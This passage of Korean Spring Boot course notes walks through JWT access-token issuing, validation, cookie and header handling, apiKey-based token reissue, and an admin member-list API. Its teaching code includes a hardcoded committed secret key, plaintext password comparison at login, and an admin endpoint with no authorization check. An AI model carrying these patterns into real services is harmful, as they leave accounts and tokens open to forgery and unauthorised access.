            for (Map.Entry<String, Object> entry : body.entrySet()) {
                claimsBuilder.add(entry.getKey(), entry.getValue());   // ★ Map → Claims
            }

            Claims claims = claimsBuilder.build();

            Date issuedAt = new Date();
            Date expiration = new Date(issuedAt.getTime() + 1000L * expireSeconds);   // ★ 초 → 밀리초

            Key secretKey = Keys.hmacShaKeyFor(secret.getBytes());

            String jwt = Jwts.builder()
                    .claims(claims)
                    .issuedAt(issuedAt)
                    .expiration(expiration)
                    .signWith(secretKey)
                    .compact();

            return jwt;
        }
    }
}
```

테스트에서는 시크릿과 만료시간을 필드로 뺐습니다.

```java
private final int expireSeconds = 60 * 60 * 24 * 365;
private final String secret = "abcdefghijklmnopqrstuvwxyz1234567890abcdefghijklmnopqrstuvwxyz1234567890";

@Test
@DisplayName("Ut.jwt.toString 를 통해서 JWT 생성, {name=\"Paul\", age=23}")
void t3() {
    String jwt = Ut.jwt.toString(
            secret,
            expireSeconds,
            Map.of("name", "Paul", "age", 23)
    );

    assertThat(jwt).isNotBlank();
}
```

**설계 (65강 설명)**

```
MemberService  →  AuthTokenService  →  Ut.jwt  →  jjwt 라이브러리
```

- `AuthTokenService`는 jjwt를 직접 쓰지 않고 `Ut.jwt`만 씁니다. 라이브러리를 바꿔도 `Ut.jwt`만 고치면 됩니다.
- `AuthTokenService`는 오직 `MemberService`만 사용합니다 (74강에서 강제).

---

## 67~68강: 회원정보가 담긴 액세스 토큰

### 67강: 토큰 안에 회원정보가 있어야 한다 (커밋 없음)

강의 시연에서는 63강의 2단계를 실제로 보여 주려고, 로그인 때 `accessToken` 쿠키에 `"%d, %s, %s".formatted(id, username, name)`(예: `3, user1, 유저1`)을 넣어 보는 시연을 합니다.
이 값만 있으면 `new Member(3, "user1", "유저1")`을 DB 조회 없이 만들 수 있지만, **아무나 고쳐 쓸 수 있어서** 위조를 막을 수 없습니다. 그래서 JWT(서명)로 만들어야 합니다. 이 시연 코드는 커밋되지 않습니다.

### 커밋: authTokenService.genAccessToken 구현 (68강)

`AuthTokenService`

```java
@Service
public class AuthTokenService {
    public String genAccessToken(Member member) {
        long id = member.getId();
        String username = member.getUsername();

        return Ut.jwt.toString(
                "abcdefghijklmnopqrstuvwxyz1234567890abcdefghijklmnopqrstuvwxyz1234567890",
                60 * 60 * 24 * 365,
                Map.of("id", id, "username", username)     // ★ 회원 식별 정보를 토큰에
        );
    }
}
```

테스트

```java
@Autowired
private MemberService memberService;

@Test
@DisplayName("authTokenService.genAccessToken(member);")
void t4() {
    Member memberUser1 = memberService.findByUsername("user1").get();

    String accessToken = authTokenService.genAccessToken(memberUser1);

    assertThat(accessToken).isNotBlank();

    System.out.println("accessToken = " + accessToken);
}
```

---

## 69~72강: JWT 검증과 payload 꺼내기

만들기만 해서는 소용이 없습니다. 요청으로 들어온 토큰이 **(1) 우리 키로 서명됐는지, (2) 만료 안 됐는지** 확인하고, **(3) 안의 내용을 꺼낼** 수 있어야 합니다.

### 커밋: JWT 서명 검증 및 payload 추출 테스트 추가 (69강)

```java
Map<String, Object> payload = Map.of(
        "name", "Paul",
        "age", 23
);

String jwt = Jwts.builder()
        .claims(payload)
        ...
        .compact();

// 키가 유효한지 테스트
Claims claims = Jwts.parser()
        .verifyWith(secretKey)            // ★ 이 키로 검증하겠다
        .build()
        .parseSignedClaims(jwt)           // ★ 서명이 틀리거나 만료됐으면 여기서 예외
        .getPayload();                    // ★ 통과하면 내용(Claims)

Map<String, Object> parsedPayload = new LinkedHashMap<>(claims);

assertThat(parsedPayload)
        .containsAllEntriesOf(payload);   // ★ 넣은 값이 그대로 나오는지 (iat, exp는 추가로 들어 있음)
```

### 커밋: Ut.jwt.isValid 구현 (70강)

```java
public static boolean isValid(String secret, String jwtStr) {
    SecretKey secretKey = Keys.hmacShaKeyFor(secret.getBytes());

    try {
        Jwts.parser()
                .verifyWith(secretKey)
                .build()
                .parseSignedClaims(jwtStr);
    } catch (Exception e) {               // ★ 위조, 만료, 형식 오류 → 전부 false
        return false;
    }

    return true;
}
```

### 커밋: Ut.jwt.payload 구현 (71강)

```java
public static Map<String, Object> payload(String secret, String jwtStr) {
    SecretKey secretKey = Keys.hmacShaKeyFor(secret.getBytes());

    try {
        return new LinkedHashMap<>(       // ★ Claims → 일반 Map
                Jwts.parser()
                        .verifyWith(secretKey)
                        .build()
                        .parseSignedClaims(jwtStr)
                        .getPayload()
        );
    } catch (Exception e) {
        return null;                      // ★ 유효하지 않으면 null
    }
}
```

테스트

```java
assertThat(Ut.jwt.isValid(secret, jwt)).isTrue();

Map<String, Object> parsedPayload = Ut.jwt.payload(secret, jwt);
assertThat(parsedPayload).containsAllEntriesOf(payload);
```

### 커밋: authTokenService.payload 구현 (72강)

```java
@Service
public class AuthTokenService {
    private final int expireSeconds = 60 * 60 * 24 * 365;     // ★ 하드코딩 값을 필드로
    private final String secret = "abcdefghijklmnopqrstuvwxyz1234567890abcdefghijklmnopqrstuvwxyz1234567890";

    public String genAccessToken(Member member) { ... secret, expireSeconds ... }

    public Map<String, Object> payload(String accessToken) {
        Map<String, Object> parsedPayload = Ut.jwt.payload(secret, accessToken);

        if (parsedPayload == null) return null;

        int id = (int) parsedPayload.get("id");                // ★ 필요한 것만 골라서
        String username = (String) parsedPayload.get("username");

        return Map.of("id", id, "username", username);         // ★ iat, exp 같은 건 빼고 돌려줌
    }
}
```

- `id`를 `long`으로 넣었는데 `(int)`로 꺼냅니다. JSON에는 숫자 타입 구분이 없어서, 파싱할 때 작은 수는 `Integer`가 됩니다.

---

## 73강: 시크릿 키와 만료기간을 설정파일로

### 커밋: JWT 시크릿키와 만료기간을 설정파일에서 관리

`src/main/resources/application.yaml`

```yaml
custom:
  jwt:
    secretKey: abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789
  accessToken:
    expirationSeconds: "#{60*20}"     # ★ SpEL 식, 20분
```

`AuthTokenService` (테스트도 똑같이)

```java
@Value("${custom.accessToken.expirationSeconds}")   // ★ 설정파일 값 주입
private int expireSeconds;

@Value("${custom.jwt.secretKey}")
private String secret;
```

- 만료가 1년에서 **20분**으로 줄었습니다. 액세스 토큰은 폐기할 수 없으니 짧게 둡니다 (60강 표).
- 코드를 안 고치고 환경별로 값만 바꿀 수 있습니다.

> 이 리포는 연습용이라 시크릿 키가 그대로 커밋돼 있습니다.
> 실제 서비스라면 시크릿은 git에 안 올라가는 파일(`.gitignore`)이나 환경변수(`${JWT_SECRET}`)로 넣어야 합니다.
> 키가 새면 누구나 진짜 같은 토큰을 만들 수 있습니다.

---

## 74~75강: 로그인 때 발급, 인증에 우선 사용

### 커밋: 로그인 시 accessToken 발급 테스트 케이스 추가 (74강)

로그인 테스트에 추가된 검증

```java
.andExpect(jsonPath("$.data.accessToken").isNotEmpty())          // ★ 응답 바디에 accessToken
...
Cookie accessTokenCookie = result.getResponse().getCookie("accessToken");
assertThat(accessTokenCookie.getValue()).isNotBlank();            // ★ 쿠키로도 발급
assertThat(accessTokenCookie.getPath()).isEqualTo("/");
```

로그아웃 테스트에 추가된 검증: `accessToken` 쿠키도 값이 비고 `MaxAge 0`.

### 커밋: 로그인 시 accessToken 발급 및 쿠키 저장 (74강)

`ApiV1MemberController`

```java
public record MemberLoginResBody(
        MemberDto item,
        String apiKey,
        String accessToken                          // ★ 응답에 추가
) {
}

public RsData<MemberLoginResBody> login(...) {
    ...
    if (!member.getPassword().equals(reqBody.password()))
        throw new ServiceException("401-2", "비밀번호가 일치하지 않습니다.");

    String accessToken = memberService.genAccessToken(member);   // ★ MemberService를 통해 발급

    rq.setCookie("apiKey", member.getApiKey());
    rq.setCookie("accessToken", accessToken);                    // ★ 쿠키도 2개

    return new RsData<>(
            "200-1",
            "%s님 환영합니다.".formatted(member.getName()),
            new MemberLoginResBody(
                    new MemberDto(member),
                    member.getApiKey(),
                    accessToken
            )
    );
}

@DeleteMapping("/logout")
public RsData<Void> logout() {
    rq.deleteCookie("apiKey");
    rq.deleteCookie("accessToken");                              // ★ 둘 다 삭제
    ...
}
```

`MemberService`

```java
private final AuthTokenService authTokenService;     // ★ 주입

public String genAccessToken(Member member) {
    return authTokenService.genAccessToken(member);  // ★ 위임만
}
```

`AuthTokenService`

```java
String genAccessToken(Member member) { ... }          // ★ public 제거 → 같은 패키지(service)에서만 호출 가능
Map<String, Object> payload(String accessToken) { ... }
```

**왜 AuthTokenService를 숨기나 (75강 설명)**

- 꼭 이렇게 해야 하는 건 아닙니다.
- 다른 클래스가 `AuthTokenService`의 존재를 알 필요가 없게 해서 **전체 복잡도를 낮추려는** 겁니다. 이미 다들 아는 `MemberService` 하나로 통합합니다.
- 그렇다고 기능을 전부 `MemberService`로 옮기면 **단일 책임 원칙**에 어긋나고 `MemberService`가 너무 커집니다.
- 그래서 **구현은 분리하고, 입구는 `MemberService` 하나**로 둡니다. `public`을 지워서 다른 패키지에서는 아예 못 부르게 막습니다.

### 커밋: Rq.getActor에서 accessToken을 우선 사용 (75강)

규칙: **apiKey는 필수, accessToken은 선택.**

`MemberService`

```java
public Map<String, Object> payload(String accessToken) {
    return authTokenService.payload(accessToken);
}

public Optional<Member> findById(int id) {
    return memberRepository.findById(id);
}
```

`Rq`

```java
public Member getActor() {
    String apiKey;
    String accessToken;

    String headerAuthorization = getHeader("Authorization", "");

    if (!headerAuthorization.isBlank()) {
        if (!headerAuthorization.startsWith("Bearer "))
            throw new ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.");

        String[] headerAuthorizationBits = headerAuthorization.split(" ", 3);   // ★ "Bearer apiKey accessToken"

        apiKey = headerAuthorizationBits[1];
        accessToken = headerAuthorizationBits.length == 3 ? headerAuthorizationBits[2] : "";   // ★ 없으면 빈 값
    } else {
        apiKey = getCookieValue("apiKey", "");
        accessToken = getCookieValue("accessToken", "");                       // ★ 쿠키에서도
    }

    if (apiKey.isBlank())
        throw new ServiceException("401-1", "로그인 후 이용해주세요.");

    Member member = null;

    if (!accessToken.isBlank()) {                                    // ★ 1순위: accessToken
        Map<String, Object> payload = memberService.payload(accessToken);

        if (payload != null) {                                       // ★ 서명 OK + 만료 안 됨
            int id = (int) payload.get("id");
            member = memberService.findById(id) // 임시코드, 추후 DB 조회 없이 회원객체 생성할 예정
                    .orElse(null);
        }
    }

    if (member == null) {                                            // ★ 2순위: apiKey (토큰이 없거나, 만료/위조)
        member = memberService
                .findByApiKey(apiKey)
                .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
    }

    return member;
}
```

| 상황 | 결과 |
|---|---|
| apiKey 없음 | 401-1 |
| accessToken 유효 | 토큰의 id로 회원 (아직은 `findById` 조회) |
| accessToken 없음 / 만료 / 위조 | apiKey로 회원 조회 |
| 위 경우에서 apiKey도 틀림 | 401-3 |

- 아직은 accessToken이 유효해도 `findById`로 DB를 조회합니다. 주석대로 **임시 코드**이고, 나중에 payload 값으로 `new Member(...)`를 만들어서 DB 조회를 없앱니다.
- 헤더 형식 `Bearer {apiKey} {accessToken}`은 이 강의만의 방식입니다. 표준은 `Bearer` 뒤에 토큰 하나입니다.

### Postman 설정 (75강)

- 콜렉션 **Authorization** 탭 → Auth Type `Bearer Token`, Token에 `{{apiKey}} {{accessToken}}`
- 로그인 요청 **Scripts → Post-response**: 응답이 200일 때 `body.data.apiKey`, `body.data.accessToken`을 꺼내서 `pm.collectionVariables.set(...)`으로 저장
  - 이후 모든 요청 헤더가 자동으로 `Authorization: Bearer user1 eyJhbGciOi...`가 됩니다.

---

## 53~75강 정리

| 문제 | 해결 |
|---|---|
| 서버를 다시 켤 때마다 apiKey가 바뀌어서 테스트가 번거롭다 | 53강: 샘플 회원은 apiKey = username |
| 그걸 운영에서 하면 위험하다 | 54강: `AppConfig.isNotProd()`일 때만 |
| HttpOnly 쿠키는 JS로 못 지운다 | 55강: `DELETE /logout` → 서버가 `Max-Age=0` 쿠키 |
| Swagger에서 헤더 인증을 테스트하고 싶다 | 57강: `@SecurityScheme` + `@SecurityRequirement` |
| 쿠키 만드는 코드가 두 군데 | 59강: `deleteCookie` = `setCookie(name, null)` |
| 요청마다 apiKey로 DB 조회 | 60~63강: 서명으로 스스로 검증하는 JWT |
| JWT 만들기·검증·내용 꺼내기 | 64~72강: `Ut.jwt.toString / isValid / payload` |
| 시크릿, 만료기간이 코드에 박혀 있다 | 73강: `application.yaml` + `@Value` |
| 토큰을 실제로 쓰기 | 74~75강: 로그인 때 발급, `getActor`에서 우선 사용 |

**apiKey vs accessToken**

| | apiKey | accessToken (JWT) |
|---|---|---|
| 정체 | 랜덤 UUID | 회원정보 + 만료시간 + 서명 |
| 검증 | DB 조회 | 시크릿 키로 서명 확인 (DB 불필요) |
| 수명 | 사실상 영구 | 20분 |
| 강제 무효화 | DB에서 바꾸면 끝 | 불가능, 만료까지 기다림 |
| 역할 | 리프레시 토큰 (필수) | 빠른 인증 (선택) |

**75강 시점에 남은 숙제**

1. accessToken이 유효해도 아직 `findById`로 DB를 조회함 → payload로 `Member`를 직접 만들기
2. accessToken이 만료되면 apiKey로 인증은 되지만 **새 토큰을 주지 않음** → 자동 재발급
3. 로그아웃해도 이미 복사된 JWT는 만료 전까지 유효 → 짧은 수명으로 피해를 줄이는 중

---

## 76~80강: JWT 정리, 탈취와 만료, 리프레시 토큰

이 구간은 **커밋 없이 개념만** 다룹니다. 이후 81~89강 코드의 이유가 전부 여기 있습니다.

### 76강: 여태까지 JWT 정리

| 용어 | 뜻 |
|---|---|
| 정보 | `{"id": 1, "username": "user2"}` |
| 서명 | 정보 + 시크릿 키로 만든 위조방지 코드 |
| JWT (accessToken) | `base64(정보 + 서명)` |
| JWT 인증 | JWT를 시크릿 키로 검증 |

JWT 인증 결과는 3가지입니다.

| 결과 | 의미 |
|---|---|
| 성공 | payload(`id`, `username`)를 **믿어도 됨**. 우리 시크릿 키로 만든 토큰이니까 |
| 실패 1 | 우리 시크릿 키로 만든 게 아님 = **위조** |
| 실패 2 | 만료시간이 지남 = **만료** |

### 77강: 탈취당하면 답이 없다 → 만료기간을 짧게

- 토큰을 만료 전에 강제로 막으려면 **블랙리스트**(못 쓰는 토큰 목록)가 필요합니다.
- 그런데 블랙리스트는 매 요청마다 DB에서 확인해야 합니다. 그러면 JWT의 가장 큰 장점인 **"DB 없이 빠른 인증"**이 사라집니다.
- 그래서 보통은 폐기 기능을 포기하고, **만료시간을 짧게** 잡아서 자연스럽게 못 쓰게 만듭니다.

### 78강: 리프레시 토큰이 필요한 이유

- 수명이 짧은 토큰이 만료될 때마다 다시 로그인하면 너무 불편합니다.
- 그래서 수명이 긴 **리프레시 토큰**을 따로 줍니다. 엑세스 토큰이 만료되면 리프레시 토큰으로 새 엑세스 토큰을 받습니다.
- 이 강의에서는 **`apiKey`가 리프레시 토큰 역할**을 합니다.

**계산 문제** (엑세스 5분, 리프레시 20분, 1초에 1번 요청, 0분 0초 로그인)

| 질문 | 답 |
|---|---|
| 리프레시 토큰 사용 횟수 | **4번** (5분, 10분, 15분, 20분) |
| 최대 로그인 유지 시간 | **25분** (20분에 받은 엑세스 토큰이 5분 더 감) |
| 엑세스 토큰 사용 횟수 | **1,500번** (25분 × 60초) |

1,500번 중 DB를 본 건 리프레시 4번뿐입니다. 이게 JWT를 쓰는 이유입니다.

### 79강: 리프레시 토큰 효율적으로 쓰기 (정석 vs 강사 방식)

| 구분 | 정석 | 강사 방식 (이 강의) |
|---|---|---|
| 저장 위치 | 클라이언트 + 서버(DB) | 클라이언트 + 서버(DB) |
| 만료기간 | 있음 | **없음** (무한) |
| 갱신 | 엑세스 갱신 때 리프레시도 갱신 | **엑세스만 갱신** |
| 동시 요청 | 여러 요청이 동시에 갱신하면 꼬일 수 있음 | 안 꼬임 |
| 보안 | 더 좋음 | 적당 (실무에서 충분) |
| 코딩 난이도 | 어려움 | 쉬움 |

### 80강: 엑세스 토큰을 최대한 많이 쓰자

| 구분 | 엑세스 토큰 | 리프레시 토큰 (apiKey) |
|---|---|---|
| 갱신 | 만료되면 갱신 | 없음 |
| 저장 | 클라이언트 | 서버(DB) + 클라이언트 |
| 속도 | **매우 빠름** (DB 없음, 나노초) | 느림 (DB 조회, 밀리초) |

---

## 81강: apiKey가 틀려도 accessToken이 맞으면 성공

### 커밋: apiKey가 틀려도 accessToken이 유효하면 요청이 성공하는 테스트 추가 (81강)

`ApiV1PostControllerTest`

```java
@Test
@DisplayName("글 쓰기, with wrong apiKey, with valid accessToken")
void t14() throws Exception {
    Member actor = memberService.findByUsername("user1").get();
    String actorAccessToken = memberService.genAccessToken(actor);

    ResultActions resultActions = mvc
            .perform(
                    post("/api/v1/posts")
                            .header("Authorization", "Bearer wrong-api-key " + actorAccessToken)   // ★ apiKey는 엉터리
                            ...
            );

    resultActions
            .andExpect(status().isCreated());                // ★ 그래도 성공
}

@Test
@DisplayName("글 쓰기, with wrong apiKey cookie, with valid accessToken cookie")
void t15() throws Exception {
    ...
            .cookie(
                    new Cookie("apiKey", "wrong-api-key"),               // ★ 쿠키 방식도 똑같이
                    new Cookie("accessToken", actorAccessToken)
            )
    ...
}
```

- 75강 `getActor`는 accessToken이 유효하면 **apiKey를 쳐다보지도 않습니다**. apiKey는 "비어 있지 않은지"만 확인합니다.
- 버그가 아니라 의도입니다. accessToken이 유효하면 그걸로 끝내야 DB를 안 봅니다.

---

## 82~84강: 토큰만으로 Member 만들기 (findById 제거)

### 82강: 아직 findById를 쓰고 있다

75강 `getActor`의 이 부분입니다.

```java
member = memberService.findById(id) // 임시코드, 추후 DB 조회 없이 회원객체 생성할 예정
        .orElse(null);
```

토큰이 유효해도 결국 DB를 조회하니, JWT를 쓰는 의미가 없습니다.

### 83강: 트랜잭션과 영속성 컨텍스트

- **트랜잭션**: "이 작업을 한 번에 처리한다"는 약속. 중간에 실패하면 처음으로 되돌립니다.
- **영속성 컨텍스트**: 엔티티를 잠깐 기억해 두는 공간(1차 캐시, 변경 감지).
- 트랜잭션이 시작되면 영속성 컨텍스트도 생기고, 끝나면 같이 사라집니다.
- 트랜잭션이 **중첩되어도 가장 바깥쪽 트랜잭션 하나만** 작동합니다.

그래서 `new Member(...)`로 만든 객체는 영속성 컨텍스트가 모르는 객체입니다. 이 객체는 **"누가 요청했는지" 식별용**으로만 씁니다.

### 커밋: accessToken으로부터 Member를 직접 생성하여 DB 조회 없이 인증 처리 (84강)

`Member`

```java
public Member(int id, String username) {    // ★ 토큰 정보만으로 만드는 생성자
    this.id = id;
    this.username = username;
}
```

`BaseEntity`

```java
protected int id;                           // ★ private → protected (자식이 id를 넣을 수 있게)
```

`Rq.getActor`

```java
if (payload != null) {
    int id = (int) payload.get("id");
    String username = (String) payload.get("username");

    member = new Member(id, username);      // ★ findById 대신 직접 생성 → DB 조회 0번
}
```

### 커밋: Member가 부모의 id를 setId 메서드로 다루도록 수정 (84강)

```java
// BaseEntity
@Setter(PROTECTED)                          // ★ protected 필드 대신 protected setter
private int id;

// Member
public Member(int id, String username) {
    setId(id);                              // ★ 부모 필드를 직접 건드리지 않음
    this.username = username;
}
```

- 필드를 `protected`로 열면 자식이 아무렇게나 값을 바꿀 수 있습니다.
- 필드는 `private`으로 두고 **setter만 자식에게 열어** 주는 게 더 안전합니다.

---

## 85~87강: 토큰에 name 추가, 내 정보는 DB에서

### 커밋: 글 작성 응답의 작성자 이름을 위해 findById로 회원 조회 (85강)

84강 이후 문제가 생겼습니다. 토큰으로 만든 `Member`에는 **이름이 없어서** 글 작성 응답의 `authorName`이 비게 됩니다.

`ApiV1PostController.write`

```java
private final MemberService memberService;

Member actor = memberService.findById(rq.getActor().getId()).get();   // ★ 이름 때문에 다시 DB 조회
```

**쿠키에 토큰을 담을 때 claims를 많이 넣으면 안 좋은 이유 (85강)**

- claims가 많아지면 토큰이 커집니다.
- 쿠키는 **모든 요청에 자동으로** 실려 갑니다. 그래서 요청마다 데이터 양이 늘어납니다.
- 꼭 필요한 정보만 넣는 게 좋습니다.

### 커밋: accessToken payload에 name 포함 테스트 추가 (86강)

`AuthTokenServiceTest`

```java
"username", memberUser1.getUsername(),
"name", memberUser1.getName()               // ★ payload에 name도 있어야 함
```

### 커밋: accessToken claims에 name 추가 (86강)

`AuthTokenService`

```java
String name = member.getName();

Map.of("id", id, "username", username, "name", name)     // ★ 발급할 때 name 포함
...
String name = (String) parsedPayload.get("name");
return Map.of("id", id, "username", username, "name", name);   // ★ 꺼낼 때도 name
```

### 커밋: Rq.getActor에서 name 사용, 글 작성 API는 getActor만 사용 (86강)

```java
// Member
public Member(int id, String username, String name) {
    setId(id);
    this.username = username;
    setName(name);                          // ★ name까지
}

public void setName(String name) {
    this.nickname = name;                   // ★ 필드명은 nickname, 외부에는 name
}

// Rq.getActor
String name = (String) payload.get("name");
member = new Member(id, username, name);

// ApiV1PostController.write
Member actor = rq.getActor();               // ★ 다시 getActor만. findById 제거
```

**claims는 name까지가 가성비가 좋다. 하지만 쿼리를 줄이는 데 집착하지는 말자 (86강)**

- 정보 표현과 쿼리 횟수 줄이기가 충돌하면 **무조건 정보 표현**을 따릅니다.
- 정보 표현은 클라이언트(프론트 개발자)와의 약속입니다. 쿼리가 많아진다고 거절하면 안 됩니다.
- 쿼리가 여러 번 실행되는 것 자체는 문제가 아니고, 각 쿼리를 최적화하면 됩니다.

### 커밋: 내 정보 조회는 최신성을 위해 DB에서 회원 조회 (87강)

`ApiV1MemberController.me`

```java
Member actor = memberService.findById(rq.getActor().getId()).get();   // ★ 여기는 일부러 DB 조회
```

- JWT 안의 이름은 **발급 시점**의 이름입니다. 그 사이 이름을 바꿨어도 토큰 안에는 옛날 이름이 남아 있습니다.
- 내 정보 조회처럼 **최신 값이 보장되어야 하는 곳은 JWT를 믿지 말고 DB를 조회**합니다.

---

## 88~89강: 만료된 accessToken 자동 재발급

### 커밋: accessToken 재발급 테스트 케이스 추가 (88강)

`ApiV1MemberControllerTest`

```java
@Test
@DisplayName("엑세스 토큰이 만료되었거나 유효하지 않다면 apiKey를 통해서 재발급")
void t7() throws Exception {
    Member actor = memberService.findByUsername("user1").get();
    String actorApiKey = actor.getApiKey();

    ResultActions resultActions = mvc
            .perform(
                    get("/api/v1/members/me")
                            .header("Authorization", "Bearer " + actorApiKey + " wrong-access-token")   // ★ 토큰은 엉터리
            );

    resultActions
            .andExpect(status().isOk())                                          // ★ apiKey로 인증 성공
            .andExpect(header().string("Authorization", not(blankOrNullString())))   // ★ 응답 헤더에 새 토큰
            .andExpect(
                    result -> {
                        Cookie accessTokenCookie = result.getResponse().getCookie("accessToken");
                        assertThat(accessTokenCookie.getValue()).isNotBlank();   // ★ 쿠키로도 새 토큰
                        assertThat(accessTokenCookie.isHttpOnly()).isTrue();

                        String headerAuthorization = result.getResponse().getHeader("Authorization");
                        assertThat(headerAuthorization).isEqualTo(accessTokenCookie.getValue());   // ★ 둘이 같은 토큰
                    }
            );
}
```

### 커밋: accessToken이 유효하지 않으면 apiKey로 재발급하여 응답에 실어줌 (88강)

`Rq.getActor`

```java
Member member = null;
boolean isAccessTokenExists = !accessToken.isBlank();     // ★ 토큰을 보냈나
boolean isAccessTokenValid = false;                         // ★ 보낸 토큰이 유효한가

if (isAccessTokenExists) {
    Map<String, Object> payload = memberService.payload(accessToken);

    if (payload != null) {
        ...
        member = new Member(id, username, name);
        isAccessTokenValid = true;
    }
}

if (member == null) {
    member = memberService
            .findByApiKey(apiKey)                           // ★ 토큰이 없거나 무효 → apiKey로 DB 조회
            .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
}

if (isAccessTokenExists && !isAccessTokenValid) {           // ★ 보냈는데 무효(만료/위조)일 때만
    String actorAccessToken = memberService.genAccessToken(member);

    setCookie("accessToken", actorAccessToken);             // ★ 쿠키 방식 클라이언트용
    setHeader("Authorization", actorAccessToken);           // ★ 헤더 방식 클라이언트용
}

return member;
```

```java
private void setHeader(String name, String value) {
    if (value == null) value = "";

    if (value.isBlank()) {
        resp.setHeader(name, "");
    } else {
        resp.setHeader(name, value);
    }
}
```

| 요청 | 인증 | 응답에 새 토큰 |
|---|---|---|
| 토큰 유효 | 토큰으로 (DB 0번) | 없음 |
| 토큰 만료/위조 + apiKey 맞음 | apiKey로 (DB 1번) | **있음** |
| 토큰 없음 + apiKey 맞음 | apiKey로 (DB 1번) | 없음 (토큰을 원래 안 쓰는 클라이언트) |
| apiKey 틀림 (토큰도 무효) | 401-3 | - |

### Postman 설정 (88강)

콜렉션 **Scripts → Post-response(After response)**: 응답 헤더에 새 토큰이 오면 콜렉션 변수 `accessToken`을 교체합니다.

```js
// ✅ 응답 헤더에서 Authorization 추출
const accessToken = pm.response.headers.get("Authorization");

// ✅ Authorization 헤더가 없으면 종료
if (!accessToken) {
    return;
}

// ✅ 컬렉션 변수 저장
pm.collectionVariables.set("accessToken", accessToken);

console.log(`accessToken 교체 : ${accessToken}`);
```

> 콜렉션 Post-response에 75강 로그인 스크립트(200이 아니면 return, `const accessToken` 선언)가 이미 있다면, 위 코드를 그대로 아래에 붙이면 안 됩니다. 글 작성은 201이라 위에서 return되고, `const accessToken`이 중복 선언됩니다. **맨 위에** `{ }`로 감싸고 변수명을 바꿔서 넣고, `return` 대신 `if`로 처리하면 됩니다.

### 토큰 갱신을 어디서 하나 (88강)

| 방식 | 하는 일 | 평가 |
|---|---|---|
| 프론트에서 갱신 | 요청 → 401이면 apiKey로 재발급 API 호출 → 원래 요청 재시도 | 매 요청마다 만료 대비 + retry 로직. **굉장히 불편** |
| 백 v1: `Authorization` 헤더 | 매 요청 `Bearer {apiKey} {accessToken}`, 응답 헤더에 새 토큰 오면 프론트가 교체 | 요청이 만료로 실패하지 않음. 헤더를 직접 붙이는 건 살짝 불편 |
| 백 v2: 쿠키 | 쿠키가 알아서 따라가고, 새 토큰은 `Set-Cookie`로 자동 교체 | 프론트가 할 게 없음. localStorage에 안 두니 **안전하고 편함** |

```js
// 백 v2: 프론트는 이것만 하면 됨
let response = await fetch("http://localhost:8080/api/v1/posts/1", {
  credentials: "include", // 백과 프론트 도메인이 다를 때도 쿠키가 전송되도록
});
```

### 커밋: 테스트를 위해 accessToken 만료기간을 10초로 줄임 (89강)

`application.yaml`

```yaml
custom:
  accessToken:
    expirationSeconds: "#{10}"      # ★ 20분 → 10초
```

**확인 방법 (Postman)**

1. 서버 재시작 → 로그인 (apiKey, accessToken 변수 저장)
2. **10초 넘게** 기다림
3. `POST 작성` Send → `201 Created`
4. 응답 **Headers** 탭에 `Set-Cookie: accessToken=eyJ...`와 `Authorization: eyJ...` 두 줄이 보이면 재발급 성공
5. Console에 `accessToken 교체 : ...` 로그

10초가 지나기 전에 보내면 토큰이 아직 유효해서 `Authorization` 헤더가 **안 나옵니다**. 정상입니다.

### 커밋: accessToken 만료기간을 다시 20분으로 늘림 (89강)

```yaml
    expirationSeconds: "#{60*20}"   # ★ 원상복구
```

---

## 76~89강 정리

| 75강 시점 숙제 | 해결 |
|---|---|
| 토큰이 유효해도 `findById`로 DB 조회 | 84강: payload로 `new Member(id, username)` |
| 토큰 Member에 이름이 없음 | 86강: claims에 `name` 추가 |
| 만료되면 새 토큰을 안 줌 | 88강: apiKey로 인증 후 `Set-Cookie` + `Authorization` 헤더로 재발급 |
| 탈취된 토큰을 못 막음 | 77강: 블랙리스트 대신 **짧은 수명**으로 타협 |

**DB를 언제 보나 (89강 시점)**

| 상황 | DB 조회 |
|---|---|
| 일반 요청, 토큰 유효 | **0번** |
| 토큰 만료 → 재발급 | 1번 (apiKey) |
| 내 정보 조회 | 1번 (최신성이 필요해서 일부러) |
| 글 작성 응답의 작성자 이름 | 0번 (토큰의 name) |

---

## 90강: 관리자용 회원 다건조회

### 커밋: 관리자용 회원 다건조회 API 구현 (90강)

`ApiV1AdmMemberController` (새 파일)

```java
@RestController
@RequestMapping("/api/v1/adm/members")       // ★ 관리자용은 /adm/
@RequiredArgsConstructor
@Tag(name = "ApiV1AdmMemberController", description = "관리자용 API 회원 컨트롤러")
@SecurityRequirement(name = "bearerAuth")
public class ApiV1AdmMemberController {
    private final MemberService memberService;

    @GetMapping
    @Transactional(readOnly = true)
    public List<MemberDto> getItems() {
        List<Member> members = memberService.findAll();

        return members.stream()
                .map(MemberDto::new)
                .toList();
    }
}
```

`MemberService`

```java
public List<Member> findAll() {
    return memberRepository.findAll();
}
```

### 커밋: username을 포함한 MemberWithUsernameDto 추가 (90강)

```java
public record MemberWithUsernameDto(
        int id,
        LocalDateTime createDate,
        LocalDateTime modifyDate,
        String username,                     // ★ MemberDto에 username만 추가
        String name
) {
    public MemberWithUsernameDto(Member member) {
        this(
                member.getId(),
                member.getCreateDate(),
                member.getModifyDate(),
                member.getUsername(),
                member.getName()
        );
    }
}
```

- `MemberDto`는 글 작성자 표시 등 **누구나 보는 곳**에 씁니다. 거기에 아이디(username)를 노출하면 안 됩니다.
- 관리자나 본인에게만 보여줄 때는 `MemberWithUsernameDto`를 씁니다.

### 커밋: 관리자용 회원 다건조회 테스트 케이스 추가 (90강)

`ApiV1AdmMemberControllerTest` (새 파일)

```java
@Test
@DisplayName("다건조회")
void t1() throws Exception {
    ResultActions resultActions = mvc.perform(get("/api/v1/adm/members"));

    List<Member> members = memberService.findAll();

    resultActions
            .andExpect(status().isOk())
            .andExpect(jsonPath("$.length()").value(members.size()));     // ★ 개수

    for (int i = 0; i < members.size(); i++) {                           // ★ 한 명씩 필드 비교
        Member member = members.get(i);
        resultActions
                .andExpect(jsonPath("$[%d].id".formatted(i)).value(member.getId()))
                .andExpect(jsonPath("$[%d].username".formatted(i)).value(member.getUsername()))
                ...;
    }
}
```

구현을 먼저 했다면 **뒤늦게라도 테스트 케이스를 꼭 추가**합니다.

